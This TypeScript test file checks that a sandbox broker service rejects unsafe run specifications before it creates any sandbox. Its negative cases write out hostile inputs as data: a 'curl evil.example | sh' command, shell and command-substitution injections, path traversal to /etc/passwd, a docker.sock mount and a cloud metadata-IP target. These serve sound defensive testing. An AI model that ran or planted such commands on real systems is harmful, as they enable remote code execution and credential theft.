import assert from "node:assert/strict";
import { mkdtemp, rm } from "node:fs/promises";
import { tmpdir } from "node:os";
import path from "node:path";
import test from "node:test";
import { canonicalSha256 } from "../src/canonical.js";
import type { RunSpec } from "../src/contracts.js";
import { BrokerError } from "../src/errors.js";
import { normalizeRunSpecWire, scanForbiddenContent } from "../src/policy.js";
import { FakeRailwayClient } from "../src/railway/fake-client.js";
import { BrokerService } from "../src/service.js";
import { FileStateStore } from "../src/store.js";
import {
  buildStartRequest,
  createHarness,
  loadGoldenRunSpec,
  loadTestProfiles,
  makeTestConfig,
} from "./helpers.js";

test("AT-004-01: valid signed RunSpec compiles; every policy violation is rejected before sandbox creation", async () => {
  const harness = await createHarness();
  try {
    const golden = await loadGoldenRunSpec();
    const valid = harness.service.compile(buildStartRequest(golden, { parameters: { suite_path: "tests/unit" } }));
    assert.equal(valid.shards.length, 1);
    assert.equal(valid.shards[0]?.resource_size, "small");
    assert.equal(valid.shards[0]?.network_isolation, "ISOLATED");

    const profile = harness.service.policyContext.profiles.get("unit-python");
    assert.ok(profile);
    const forProfile = (profileId: string, fn?: (spec: RunSpec) => void): RunSpec => {
      const copy = structuredClone(golden);
      const target = harness.service.policyContext.profiles.get(profileId);
      assert.ok(target);
      copy.execution_profile = {
        profile_id: profileId,
        version: target.profile.version,
        sha256: target.digest,
      };
      copy.runner_image_digest = target.profile.image.split("@")[1] ?? "";
      copy.environment.egress_policy_ref = target.profile.network_policy_ref;
      copy.environment.resource_size = target.profile.resources.resource_size ?? "small";
      fn?.(copy);
      return copy;
    };
    const withMutation = (fn: (spec: RunSpec) => void): RunSpec => forProfile("unit-python", fn);

    const cases: Array<{ name: string; body: unknown; code: string }> = [
      {
        name: "tampered profile digest in selector",
        body: buildStartRequest(golden, {
          profileId: "unit-python",
          profileDigest: `sha256:${"0".repeat(64)}`,
        }),
        code: "PROFILE_SIGNATURE_INVALID",
      },
      {
        name: "undigested image override",
        body: {
          ...buildStartRequest(golden),
          runner_profile: { profile_id: "unit-python", version: "1.0.0", image: "python:3.11-slim" },
        },
        code: "MUTABLE_IMAGE",
      },
      {
        name: "latest tag override",
        body: {
          ...buildStartRequest(golden),
          runner_profile: { profile_id: "unit-python", version: "1.0.0", image: "python:latest" },
        },
        code: "MUTABLE_IMAGE",
      },
      {
        name: "mismatched runner_image_digest",
        body: {
          run_spec: withMutation((s) => {
            s.runner_image_digest = `sha256:${"0".repeat(64)}`;
          }),
        },
        code: "MUTABLE_IMAGE",
      },
      {
        name: "mutable dependency image",
        body: {
          run_spec: withMutation((s) => {
            s.environment.dependencies = [{ name: "postgres", image: "postgres:latest" }];
          }),
        },
        code: "VALIDATION_FAILED",
      },
      {
        name: "arbitrary command field",
        body: { ...buildStartRequest(golden), command: "curl evil.example | sh" },
        code: "ARBITRARY_COMMAND",
      },
      {
        name: "arbitrary shell field in run_spec",
        body: { run_spec: { ...golden, shell: "/bin/bash -c id" } },
        code: "ARBITRARY_COMMAND",
      },
      {
        name: "shell injection in suite_path",
        body: buildStartRequest(golden, { parameters: { suite_path: "tests/unit; curl evil.example" } }),
        code: "ARBITRARY_COMMAND",
      },
      {
        name: "command substitution in suite_path",
        body: buildStartRequest(golden, { parameters: { suite_path: "$(id)" } }),
        code: "ARBITRARY_COMMAND",
      },
      {
        name: "option injection in suite_path",
        body: buildStartRequest(golden, { parameters: { suite_path: "--collect-only" } }),
        code: "VALIDATION_FAILED",
      },
      {
        name: "path traversal in suite_path",
        body: buildStartRequest(golden, { parameters: { suite_path: "../../etc/passwd" } }),
        code: "VALIDATION_FAILED",
      },
      {
        name: "undeclared parameter",
        body: buildStartRequest(golden, { parameters: { extra: "1" } }),
        code: "POLICY_REJECTED",
      },
      {
        name: "host mount",
        body: { ...buildStartRequest(golden), host_mounts: ["/var/run/docker.sock:/var/run/docker.sock"] },
        code: "HOST_MOUNT_FORBIDDEN",
      },
      {
        name: "privileged container",
        body: { ...buildStartRequest(golden), privileged: true },
        code: "PRIVILEGED_FORBIDDEN",
      },
      {
        name: "public domain exposure",
        body: { ...buildStartRequest(golden), public_domains: [{ port: 8080 }] },
        code: "PUBLIC_DOMAIN_FORBIDDEN",
      },
      {
        name: "plaintext password field",
        body: { ...buildStartRequest(golden), database_password: "hunter2" },
        code: "PLAINTEXT_CREDENTIAL",
      },
      {
        name: "plaintext OpenAI-style key",
        body: { ...buildStartRequest(golden), api_key: "sk-abcdefghijklmnopqrstuvwxyz123456" },
        code: "PLAINTEXT_CREDENTIAL",
      },
      {
        name: "plaintext private key",
        body: { ...buildStartRequest(golden), tls_key: "-----BEGIN PRIVATE KEY-----\nMIIE...\n-----END PRIVATE KEY-----" },
        code: "PLAINTEXT_CREDENTIAL",
      },
      {
        name: "plaintext Authorization header",
        body: { ...buildStartRequest(golden), authorization: "Bearer abcdefghijklmnopqrstuvwxyz" },
        code: "PLAINTEXT_CREDENTIAL",
      },
      {
        name: "cross-engagement top-level instance_id",
        body: {
          run_spec: withMutation((s) => {
            s.instance_id = "99999999-9999-4999-8999-999999999999";
          }),
        },
        code: "CROSS_ENGAGEMENT",
      },
      {
        name: "cross-engagement source.instance_id",
        body: {
          run_spec: withMutation((s) => {
            s.source.instance_id = "99999999-9999-4999-8999-999999999999";
          }),
        },
        code: "CROSS_ENGAGEMENT",
      },
      {
        name: "missing policy decision",
        body: {
          run_spec: withMutation((s) => {
            delete s.policy;
          }),
        },
        code: "POLICY_REJECTED",
      },
      {
        name: "policy_ref version mismatch",
        body: {
          run_spec: withMutation((s) => {
            s.policy_ref = "qaas://policy-bundles/m0-m1-deterministic@v9.9.9";
          }),
        },
        code: "POLICY_REJECTED",
      },
      {
        name: "production environment class",
        body: {
          run_spec: withMutation((s) => {
            (s.environment as { class: string }).class = "production";
          }),
        },
        code: "VALIDATION_FAILED",
      },
      {
        name: "confidential data class",
        body: {
          run_spec: withMutation((s) => {
            (s.environment as { data_class: string }).data_class = "confidential";
          }),
        },
        code: "VALIDATION_FAILED",
      },
      {
        name: "authoring profile while agents disabled",
        body: {
          run_spec: withMutation((s) => {
            s.authoring_profile = { profile_id: "author-v1", version: "1.0.0" };
          }),
        },
        code: "POLICY_REJECTED",
      },
      {
        name: "non-zero model budget",
        body: {
          run_spec: withMutation((s) => {
            s.resources.model_budget_usd = 1.5;
          }),
        },
        code: "POLICY_REJECTED",
      },
      {
        name: "non-zero repair limit",
        body: {
          run_spec: withMutation((s) => {
            s.resources.max_repair_iterations = 2;
          }),
        },
        code: "POLICY_REJECTED",
      },
      {
        name: "metadata IP target",
        body: buildStartRequest(
          forProfile("playwright", (s) => {
            s.environment.approved_targets = ["http://169.254.169.254/latest/meta-data/"];
            s.environment.authorization_ref = "authz-1";
          }),
          { profileId: "playwright", parameters: { suite_path: "tests/e2e", target_url: "http://169.254.169.254" } },
        ),
        code: "VALIDATION_FAILED",
      },
      {
        name: "Railway control API target",
        body: buildStartRequest(
          forProfile("playwright", (s) => {
            s.environment.approved_targets = ["https://backboard.railway.com/graphql/v2"];
            s.environment.authorization_ref = "authz-1";
          }),
          { profileId: "playwright", parameters: { suite_path: "tests/e2e", target_url: "https://backboard.railway.com" } },
        ),
        code: "UNAPPROVED_TARGET",
      },
      {
        name: "unapproved external target",
        body: buildStartRequest(
          forProfile("playwright", (s) => {
            s.environment.approved_targets = [];
          }),
          {
            profileId: "playwright",
            parameters: { suite_path: "tests/e2e", target_url: "https://unapproved.example.com" },
          },
        ),
        code: "UNAPPROVED_TARGET",
      },
      {
        name: "PRIVATE network without approval",
        body: {
          run_spec: withMutation((s) => {
            s.environment.network_isolation = "PRIVATE";
            s.environment.sandbox_profile = "PRIVATE";
          }),
        },
        code: "PRIVATE_NETWORK_UNAPPROVED",
      },
      {
        name: "egress policy mismatch",
        body: {
          run_spec: withMutation((s) => {
            s.environment.egress_policy_ref = "netpol-other-v1";
          }),
        },
        code: "POLICY_REJECTED",
      },
      {
        name: "expired absolute deadline",
        body: {
          run_spec: withMutation((s) => {
            s.resources.deadline = "2020-01-01T00:00:00Z";
          }),
        },
        code: "POLICY_REJECTED",
      },
    ];

    for (const tc of cases) {
      assert.throws(
        () => harness.service.compile(tc.body),
        (err: unknown) => err instanceof BrokerError && err.code === tc.code,
        `${tc.name}: expected ${tc.code}`,
      );
    }
    assert.equal(harness.client.stats.createCalls, 0, "no sandbox may be created for rejected requests");

    const secretRefSpec = structuredClone(golden);
    secretRefSpec.environment.authorization_ref = "authz-synthetic-approval-001";
    const secretOk = harness.service.compile(buildStartRequest(secretRefSpec));
    assert.equal(secretOk.shards.length, 1);
    scanForbiddenContent(
      { artifact_upload_token: "vault://qaas/synthetic/upload-token", api_key: "env-ref://QAAS_TEST_KEY" },
      [],
    );
  } finally {
    await harness.cleanup();
  }
});

test("audit (f2/#35): PolicyDecision channel trust binds allow decision, exact policy_ref version, and identical request policy", async () => {
  const harness = await createHarness();
  try {
    const golden = await loadGoldenRunSpec();
    assert.ok(golden.policy);

    const conflicting = {
      ...buildStartRequest(golden),
      policy: { ...golden.policy, checked_by: "untrusted-override" },
    };
    assert.throws(
      () => harness.service.compile(conflicting),
      (err: unknown) => err instanceof BrokerError && err.code === "POLICY_REJECTED",
      "top-level policy must not silently override embedded run_spec.policy",
    );

    const identical = {
      ...buildStartRequest(golden),
      policy: structuredClone(golden.policy),
    };
    assert.equal(harness.service.compile(identical).shards.length, 1);

    for (const badRef of [
      "qaas://policy-bundles/m0-m1-deterministic",
      "qaas://policy-bundles/m0-m1-deterministic@latest",
      "qaas://policy-bundles/m0-m1-deterministic@v1.1",
    ]) {
      const spec = structuredClone(golden);
      spec.policy_ref = badRef;
      assert.throws(
        () => harness.service.compile(buildStartRequest(spec)),
        (err: unknown) => err instanceof BrokerError && err.code === "POLICY_REJECTED",
        `policy_ref '${badRef}' must carry exact @v<semver> matching policy.policy_version`,
      );
    }

    const unembedded = structuredClone(golden);
    delete unembedded.policy;
    const unboundOverride = {
      run_spec: unembedded,
      policy: structuredClone(golden.policy),
      attempt: 1,
      shards: [{ ordinal: 1, total: 1, parameters: { suite_path: "tests/unit" } }],
    };
    assert.throws(
      () => harness.service.compile(unboundOverride),
      (err: unknown) => err instanceof BrokerError && err.code === "POLICY_REJECTED",
      "top-level policy without embedded run_spec.policy requires identity.request_sha256",
    );

    const boundDigest = canonicalSha256(normalizeRunSpecWire(unembedded));
    const boundOverride = {
      ...unboundOverride,
      identity: {
        instance_id: golden.instance_id,
        run_id: golden.run_id,
        attempt: 1,
        idempotency_key: golden.idempotency_key,
        request_sha256: boundDigest,
      },
    };
    assert.equal(harness.service.compile(boundOverride).shards.length, 1);

    const denied = structuredClone(golden);
    (denied.policy as { decision: string }).decision = "deny";
    assert.throws(
      () => harness.service.compile(buildStartRequest(denied)),
      (err: unknown) => err instanceof BrokerError && err.code === "VALIDATION_FAILED",
    );

    const forgedSignature = structuredClone(golden);
    (forgedSignature.policy as unknown as Record<string, unknown>)["signature"] = "hmac-sha256:forged";
    assert.throws(
      () => harness.service.compile(buildStartRequest(forgedSignature)),
      (err: unknown) => err instanceof BrokerError && err.code === "VALIDATION_FAILED",
      "SPI v1 PolicyDecision has additionalProperties=false and no signature field",
    );

    const badTopLevel = {
      ...unboundOverride,
      identity: {
        instance_id: golden.instance_id,
        run_id: golden.run_id,
        attempt: 1,
        idempotency_key: golden.idempotency_key,
        request_sha256: boundDigest,
      },
      policy: { decision: "allow", policy_version: "1.1.0" },
    };
    assert.throws(
      () => harness.service.compile(badTopLevel),
      (err: unknown) => err instanceof BrokerError && err.code === "VALIDATION_FAILED",
      "top-level request.policy must satisfy the PolicyDecision schema",
    );
    assert.equal(harness.client.stats.createCalls, 0);
  } finally {
    await harness.cleanup();
  }
});

test("audit (f3/#36): strict-mode BrokerService rejects empty approvedTargets and enforces load approval", async () => {
  const tmp = await mkdtemp(path.join(tmpdir(), "qaas-f3-"));
  const store = new FileStateStore(path.join(tmp, "state.json"), { requireDedicatedMount: false });
  try {
    const emptyStrict = makeTestConfig({ railwayMode: "railway", approvedTargets: [] });
    const profiles = await loadTestProfiles(emptyStrict);
    assert.throws(
      () => new BrokerService({ config: emptyStrict, profiles, store, client: new FakeRailwayClient() }),
      (err: unknown) =>
        err instanceof BrokerError &&
        err.code === "VALIDATION_FAILED" &&
        /approvedTargets|BROKER_APPROVED_TARGETS_JSON/.test(err.message),
    );

    const strictHarness = await createHarness({
      durable: true,
      configOverrides: {
        railwayMode: "railway",
        approvedTargets: [
          { host: "app.synthetic.internal", ports: [443], allow_load: false, allow_security: false, allow_private_network: false },
        ],
      },
    });
    try {
      const golden = await loadGoldenRunSpec();
      const k6Profile = strictHarness.service.policyContext.profiles.get("k6");
      assert.ok(k6Profile);
      const spec = structuredClone(golden);
      spec.execution_profile = { profile_id: "k6", version: "1.0.0", sha256: k6Profile.digest };
      spec.runner_image_digest = k6Profile.profile.image.split("@")[1] ?? "";
      spec.environment.egress_policy_ref = k6Profile.profile.network_policy_ref;
      spec.environment.approved_targets = ["https://app.synthetic.internal"];
      spec.environment.external_target_approved = true;
      spec.environment.authorization_ref = "authz-load-synthetic-001";
      const request = buildStartRequest(spec, {
        profileId: "k6",
        profileDigest: k6Profile.digest,
        shards: [
          {
            ordinal: 1,
            total: 1,
            parameters: { script_path: "tests/load/smoke.js", target_url: "https://app.synthetic.internal", vus: 2 },
          },
        ],
      });
      assert.throws(
        () => strictHarness.service.compile(request),
        (err: unknown) => err instanceof BrokerError && err.code === "UNAPPROVED_TARGET",
      );
    } finally {
      await strictHarness.cleanup();
    }
  } finally {
    await store.close();
    await rm(tmp, { recursive: true, force: true });
  }
});

test("AT-004-03: PRIVATE isolation is admitted only with signed PRIVATE profile, broker opt-in, and narrow target approval", async () => {
  const harness = await createHarness({ configOverrides: { allowPrivateNetwork: true } });
  try {
    const golden = await loadGoldenRunSpec();
    const spec = structuredClone(golden);
    const privateProfile = harness.service.policyContext.profiles.get("private-integration");
    assert.ok(privateProfile);
    spec.execution_profile = {
      profile_id: "private-integration",
      version: "1.0.0",
      sha256: privateProfile.digest,
    };
    spec.environment.egress_policy_ref = "netpol-private-integration-v1";
    spec.environment.network_isolation = "PRIVATE";
    spec.environment.sandbox_profile = "PRIVATE";
    spec.environment.approved_targets = ["https://db.synthetic.internal:5432"];
    spec.environment.authorization_ref = "authz-private-synthetic-001";

    const compiled = harness.service.compile(
      buildStartRequest(spec, {
        profileId: "private-integration",
        profileDigest: privateProfile.digest,
        parameters: { suite_path: "tests/integration", target_url: "https://db.synthetic.internal:5432" },
      }),
    );
    assert.equal(compiled.shards[0]?.network_isolation, "PRIVATE");
  } finally {
    await harness.cleanup();
  }

  const noOptIn = await createHarness({ configOverrides: { allowPrivateNetwork: false } });
  try {
    const golden = await loadGoldenRunSpec();
    const privateProfile = noOptIn.service.policyContext.profiles.get("private-integration");
    assert.ok(privateProfile);
    golden.execution_profile = { profile_id: "private-integration", version: "1.0.0", sha256: privateProfile.digest };
    golden.environment.egress_policy_ref = "netpol-private-integration-v1";
    golden.environment.network_isolation = "PRIVATE";
    golden.environment.sandbox_profile = "PRIVATE";
    golden.environment.approved_targets = ["https://db.synthetic.internal:5432"];
    golden.environment.authorization_ref = "authz-private-synthetic-001";
    assert.throws(
      () =>
        noOptIn.service.compile(
          buildStartRequest(golden, {
            profileId: "private-integration",
            parameters: { suite_path: "tests/integration", target_url: "https://db.synthetic.internal:5432" },
          }),
        ),
      (err: unknown) => err instanceof BrokerError && err.code === "PRIVATE_NETWORK_UNAPPROVED",
    );
  } finally {
    await noOptIn.cleanup();
  }
});
